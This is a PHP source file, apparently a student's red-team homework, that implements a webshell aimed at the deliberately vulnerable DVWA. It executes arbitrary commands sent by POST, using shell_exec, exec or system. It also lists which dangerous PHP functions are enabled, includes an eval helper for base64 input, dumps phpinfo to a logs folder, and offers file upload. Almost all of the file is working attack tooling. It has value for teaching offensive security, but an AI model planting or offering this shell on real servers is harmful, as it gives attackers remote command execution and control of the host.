<?php 

    /**
     * @Author: Andrea Pallotta
     * @Email: ap4534@rit.edu / andreapallotta9@gmail.com
     * @Class: CSEC.473.01
     * @Title: Homework 3 - Redteam Tool-2201 v2
     * @Description: Custom webshell that allows to execute unix and windows commands. 
     *               Runs only on DVWAs (Damn Vulnerable Web Application). 
     *               On a secured server, gaining escalated priviliges to actually run anything is 
     *               complicated because there are not a lot of vulnerabilities that can be exploited
     */

    include_once 'utilities.php';

    // check if exec is available
    function isCallable($fun) {
        return is_callable($fun) && function_exists($fun) 
            && !in_array($fun, array_map("trim", explode(", ", ini_get("disable_functions")))) 
            && strtolower(ini_get("safe_mode")) != 1;
    }

    // return cmd as base64 string
    function base64Cmd($cmd) {
            return base64_encode($cmd);
    }

    // return cmd as utf-8 string
    function utf8Cmd($cmd) {
        return base64_decode($cmd);
    }

    // decode and evaluate a based 64 string
    function inflateCmd($cmd) {
        eval(utf8Cmd(base64Cmd($cmd)));
    }

    // create folder based of pwd
    function createFolder($folderName) {
        $path = basename(__DIR__);

            if (!is_dir($path . $folderName)) {
                mkdir($folderName, 0777, true);
            } else {
                echo 'Dir exists.';
            }      
    }

    // write a utf-8 based content to a file
    function writeToFile($fileName, $info) {
            $file = fopen($fileName, "w+");
            fwrite($file, $info);
            fclose($file);
    }

?>


<!DOCTYPE html> 
<html>
    <head>
        <!-- Title is the current url -->
        <title>
            <?php "http://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]" ?>
        </title>
    </head>

    <body>

        <div>
            <p>
                <h1>Available useful PHP functions</h1><br />
                <pre>
                    <?php 
                        // print out which of the listed commands are enabled
                        print_r(preg_grep("/^(system|exec|shell_exec|passthru|proc_open|popen|curl_exec|curl_multi_exec|parse_ini_file|show_source)$/", get_defined_functions(TRUE)["internal"])); 
                    ?>
                </pre>


                <?php 

                    // if shell_exec is enabled, use it
                    if (!empty($_POST['cmd'])) {
                        if (isCallable("shell_exec")) {
                            $cmd = shell_exec($_POST['cmd']);
                        } else {
                            // if shell_exec is not enabled, use exec if it's enabled
                            if (isCallable("exec")) {
                                $cmd = exec($_POST['cmd']);
                            } else {
                                // if shell_exec and exec are not enabled, use system if it's enabled
                                if (isCallable("system")) {
                                    $cmd = system($_POST['cmd']);
                                }
                            }
                        }
                    }

                    // create a folder "logs" and save phpinfo() into a file
                    createFolder('logs');
                    chdir('logs');
                    writeToFile('phpinfo', print_r(phpinfo2array(), true));
                    echo 'phpinfo() has been saved to ' . basename(__DIR__);
                ?>
            </p>
        </div>

        <h1>Target Info</h1>
        <!-- Print out the information about the server -->
        <div>
            <p>IPv4: <?php echo $_SERVER['SERVER_ADDR'];?></p>
            <p>Port: <?php echo $_SERVER['SERVER_ADDR'];?></p>
            <p>CWD: <?php echo basename(__FILE__);?></p>
        </div>

        <hr />

        <h1>Execute</h1>

        <!-- Form containing all the functionalities that can be utilized to exploit the target -->
        <div>
            <form method="POST" enctype="multipart/form-data">
                <div id="row" style="display: flex; flex-direction: row; padding: 3px;">
                    <label for="cmd"><strong>Cmd</strong></label>
                    <!-- this is the input of the command to be executed. It validates the content and converts spechial chars into html entities -->
                    <input type="text" name="cmd" id="cmd" value="<?= htmlspecialchars($_POST['cmd'], ENT_QUOTES, 'UTF-8') ?>"
                        onfocus="this.setSelectionRange(this.value.length, this.value.length);" autofocus required>
                </div>
                
                <!-- this is the input to upload files. Multiple files are allowed and their name will be printed before execution -->
                <div class="row" style="display: flex; flex-direction: row; padding: 3px;">
                    <label for="uploadFile"><strong>Upload File</strong></label>
                    <input type="file" name="uploadFile" id="uploadFile" onchange="javascript:updateUploadFileList()" multiple>
                </div>

                <div id="uploadFilesList"></div>

                <button type="submit">Execute</button>
            </form>
        </div>

        <hr />

        <div>
            
            <?php 
                // check that form method is POST
                if ($_SERVER['REQUEST_METHOD'] === 'POST'): 
            ?>
            <h1>Output</h1>

            <?php 
                // if cmd has been set to one of the functions listed above (shell_exec, exec, or system) and it's not null
                if (isset($cmd)): 
            ?>
                <pre>
                    <?php
                        // print the html entities from the executed command 
                        echo htmlspecialchars($cmd, ENT_QUOTES, 'UTF-8') 
                    ?>
                </pre>
            
            <?php 
                // if $cmd is null
                else: 
            ?>
                <pre><small>No result.</small></pre>
            <?php endif; ?>
        <?php endif; ?>
        </div>
    </body>

    <script>
        updateUploadFileList = function() {
            var input = document.getElementById('uploadFile');
            var output = document.getElementById('uploadFilesList');
            var children = "";

            for (var i = 0; i < input.files.length; ++i) {
                children += '<li>' + input.files.item(i).name + '</li>';
            }
            output.innerHTML = '<ul>'+children+'</ul>';
        }
    </script>

</html>